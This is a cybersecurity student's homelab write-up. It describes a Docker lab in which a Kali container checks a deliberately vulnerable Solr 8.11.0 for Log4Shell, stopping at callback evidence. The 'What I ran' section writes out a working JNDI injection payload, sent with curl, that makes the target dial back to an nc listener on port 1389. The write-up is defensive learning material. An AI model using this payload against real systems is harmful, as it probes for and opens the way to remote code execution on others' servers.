# H1 Sandbox

Isolated Docker lab: two Ubuntu workstations, a Kali operator, and a known-vulnerable Apache Solr 8.11.0 target ([Vulhub](https://github.com/vulhub/vulhub)).

**Authorized homelab only.** This is not a scan of, or an attack against, any system I do not own.

This write-up stops at **callback evidence** for [CVE-2021-44228](https://nvd.nist.gov/vuln/detail/CVE-2021-44228) (Log4Shell). It does not demonstrate remote code execution.

---

## Purpose

Practice safe lab design: private networks, a disposable target, and an honest read of evidence.

Hiring question: *can I draw the path, name the vulnerability class, and say what a `200 OK` does not prove?*

---

## Topology

`docker run` with no `--network` joins Docker’s default **`bridge`**, not `h1-sandbox`. `attacker` and `solr-lab` share `bridge`. The Ubuntu pair is a separate island.

The Log4Shell check is **two conversations**, not one:

1. **I** call Solr on **8983** (HTTP).
2. **Solr** calls me on **1389** (JNDI/LDAP callback).

```mermaid
flowchart LR
  subgraph host["Docker host"]
    ui["browser :8983"]
  end
  ui -->|"-p 8983:8983"| solr

  subgraph br["bridge · default"]
    kali["attacker  172.17.0.3<br/>Kali · nc :1389"]
    solr["solr-lab  172.17.0.2<br/>Solr :8983"]
    kali -->|"1. HTTP"| solr
    solr -->|"2. callback"| kali
  end

  subgraph sb["h1-sandbox"]
    u1["ubuntu-container"]
    u2["ubuntu-container-2"]
    u1 --- u2
  end
```

| Name | Network | Role |
| --- | --- | --- |
| `ubuntu-container` / `ubuntu-container-2` | `h1-sandbox` | Generic Linux workstations |
| `attacker` | `bridge` · **172.17.0.3** | Kali operator; listener on **1389** |
| `solr-lab` | `bridge` · **172.17.0.2** | Vulnerable Solr 8.11.0 |
| host `:8983` | publish | Browser access to Solr Admin |

IPs change if containers are recreated. Putting Kali on `h1-sandbox` would put the Ubuntu hosts in the same blast radius.

---

## How the check works (plain language)

Solr is a **shop**. Port **8983** is the **front counter**. Log4j is the **guestbook** in the back. Kali’s `nc` on **1389** is **my phone**, already ringing on.

I still ask a normal counter question (`/solr/admin/cores`). Hidden in that question is a note the old guestbook treats as: **“call this number.”**

- The clerk hands me a **receipt** — HTTP **200** and core JSON. Same kind of receipt as a clean visit. That is **not** the guestbook, and **not** proof of Log4Shell.
- In the back, the guestbook **picks up the shop’s phone and dials me**. `nc` shows `connect from 172.17.0.2`. **That** is the callback.

I did not send Solr a special “JNDI API.” I sent **ordinary HTTP**. Log4j saw a **JNDI lookup** in text it logged. JNDI is Java’s phone book. LDAP is one way to ask a directory for a name. Solr then became a **client** and asked **my** port 1389 for that name.

```
Me  ──HTTP──►  Solr :8983     I started this  (receipt / 200)
Me  :1389  ◄──LDAP──  Solr     Solr started this  (callback)
```

**Why this is easy to miss:** the receipt can look healthy while the shop is already calling out. Alerts that only watch HTTP errors stay quiet. You hunt **egress**, **log patterns**, and **unexpected connections**.

**What this is not**

- Not `shell://` or SSH on port **22**. JNDI speaks names like **LDAP / RMI / DNS**, not a shell URL.
- Not pasting a Java program into the Solr URL. The counter question is still “call this number.” Hostile code, if it ever ran, would be **the answer to Solr’s call**, not the HTTP query.
- Not a supply-chain *attack* (nobody planted a trojaned update). It is a **transitive dependency** bug in Log4j, which Solr already shipped.
- `nc` only proves the phone **rang**. A real attacker would run a service that **answers** LDAP automatically (sometimes called a callback or C2 listener). This lab does not build that.

The same guestbook bug can fire from anything an app **logs** (headers, usernames, search boxes), not only this Solr URL. A callback can later leak small values in the lookup, or — on some old JDKs, with a real directory answer — load code. I only proved the **call-out**.

---

## Direct vs transitive

The tree is **parent → child** (depth). Transitive is **under** Solr, not beside it.

```text
this lab
 └── Solr 8.11.0          direct  (I chose to run this)
      └── Log4j 2.14.1    transitive / indirect  (Solr pulled this in)
```

| Term | Meaning | Here |
| --- | --- | --- |
| **Direct dependency vulnerability** | CVE in the package I pinned | Would be a *Solr-core* bug. Not this CVE. |
| **Transitive dependency vulnerability** | CVE in something that package pulled in | **Log4Shell.** Log4j under Solr. |

OWASP name for the same idea: **vulnerable and outdated components** (A06:2021).

---

## What I ran

Workstations stay on `h1-sandbox`. Target and operator:

```bash
docker pull vulhub/solr:8.11.0
docker run -d --name solr-lab -p 8983:8983 vulhub/solr:8.11.0

docker build -t kali .          # Kali Dockerfile in this write-up
docker run -it --name attacker kali
```

On Kali, `ip a` was missing (**`iproute2`** not installed). Address came from `hostname -I` → `172.17.0.3`. Solr was `172.17.0.2`.

```bash
TARGET=172.17.0.2
KALI=172.17.0.3

nc -lvnp 1389
curl -g -v "http://$TARGET:8983/solr/admin/cores?foo=\${jndi:ldap://$KALI:1389/x}"
```

`-g` stops curl from treating `{}` as globbing. **1389** is a lab listen port, not LDAP’s well-known **389**.

| Evidence | Means |
| --- | --- |
| `HTTP/1.1 200 OK` + `demo` core JSON | Front counter worked. **Not** proof of Log4Shell. |
| `Connection #0 ... left intact` | HTTP **keep-alive** on **8983**. Still not the callback. |
| `nc`: `connect ... from 172.17.0.2` | **Solr dialed Kali:1389.** This is the proof. |
| Binary junk on `nc` | LDAP bytes hitting a dummy listener. **Not a shell.** |

---

## Tools and images

| Tool | Role |
| --- | --- |
| Docker / `bridge` / `h1-sandbox` | Isolation and addressing |
| Ubuntu 24.04 | Workstations |
| Kali (`kalilinux/kali-last-release`) | Operator |
| Solr 8.11.0 + Log4j 2.14.1 | Target + nested library |
| `curl` / `nc` | HTTP request / listen for callback |

Ubuntu:

```dockerfile
FROM ubuntu:24.04
RUN apt-get update && \
    apt-get install -y curl vim iputils-ping net-tools && \
    apt-get clean
CMD ["/bin/bash"]
```

Kali (`docker build -t kali .`):

```dockerfile
FROM kalilinux/kali-last-release:latest
ENV DEBIAN_FRONTEND=noninteractive
RUN apt update && apt upgrade -y && \
    apt install -y curl iputils-ping nmap netcat-traditional && \
    apt clean && rm -rf /var/lib/apt/lists/*
CMD ["/bin/bash"]
```

`CMD ["/bin/bash"]` is what `docker run` starts. `docker exec -it attacker /bin/bash` starts a **second** shell in an already-running container.

Visiting `http://localhost:8983` is how **I** connect. It does not tighten Docker’s listen address. `-p 8983:8983` binds every host interface; `-p 127.0.0.1:8983:8983` is loopback only. Container-to-container traffic on `bridge` does not use that publish.

---

## Skills

- Custom Kali image, named containers, default `bridge` vs `h1-sandbox`
- Callback evidence vs a healthy HTTP 200
- Log4Shell as a **transitive** Log4j CVE, not a direct Solr bug and not proven RCE

## Author

**Eric Lee** · cybersecurity student  
University of Arkansas-Pulaski Technical College
